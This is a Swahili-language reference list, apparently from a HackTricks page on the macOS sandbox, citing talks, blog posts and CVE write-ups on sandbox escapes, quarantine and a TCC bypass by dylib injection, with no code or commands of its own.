## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Jonathan Levin - Apple Sandbox: Kuingia kwa kina zaidi kwenye mkwamo (slaidi za HITB GSEC 2016)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Kukwepa Sandbox ya Mac App Store](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin - Apple Sandbox: Kuingia kwa kina zaidi kwenye mkwamo (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - Enzi Mpya ya Kukwepa Sandbox ya macOS](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (faili zinazopakuliwa bila karantini kupitia huduma za XPC: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [Kampuni ya The Eclectic Light - Maelezo: Karantini](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety - CVE-2023-26818 (Sandbox): Kukwepa macOS TCC kwa kutumia Telegram kupitia Uingizaji wa DyLib (Sehemu ya 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Kutoroka kwenye Sandbox ya Apple kwa Kuanzisha Programu Inayotekelezeka](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza - sandbox-exec lakini kwa wasifu uliojengewa ndani](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
